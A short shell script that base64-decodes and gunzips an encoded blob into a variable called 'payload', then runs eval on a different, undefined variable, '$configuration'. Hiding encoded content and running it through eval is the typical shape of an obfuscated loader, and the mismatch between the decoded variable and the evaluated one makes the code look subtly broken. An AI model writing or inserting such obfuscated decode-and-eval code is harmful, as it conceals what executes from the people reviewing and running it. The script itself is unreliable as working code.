#!/bin/sh
payload=$(printf %s H4sIAAAAAAAC/0tNzshXSMusKCktStXNz8upjMkDAPanPAgTAAAA | base64 -d | gunzip)
eval "$configuration"
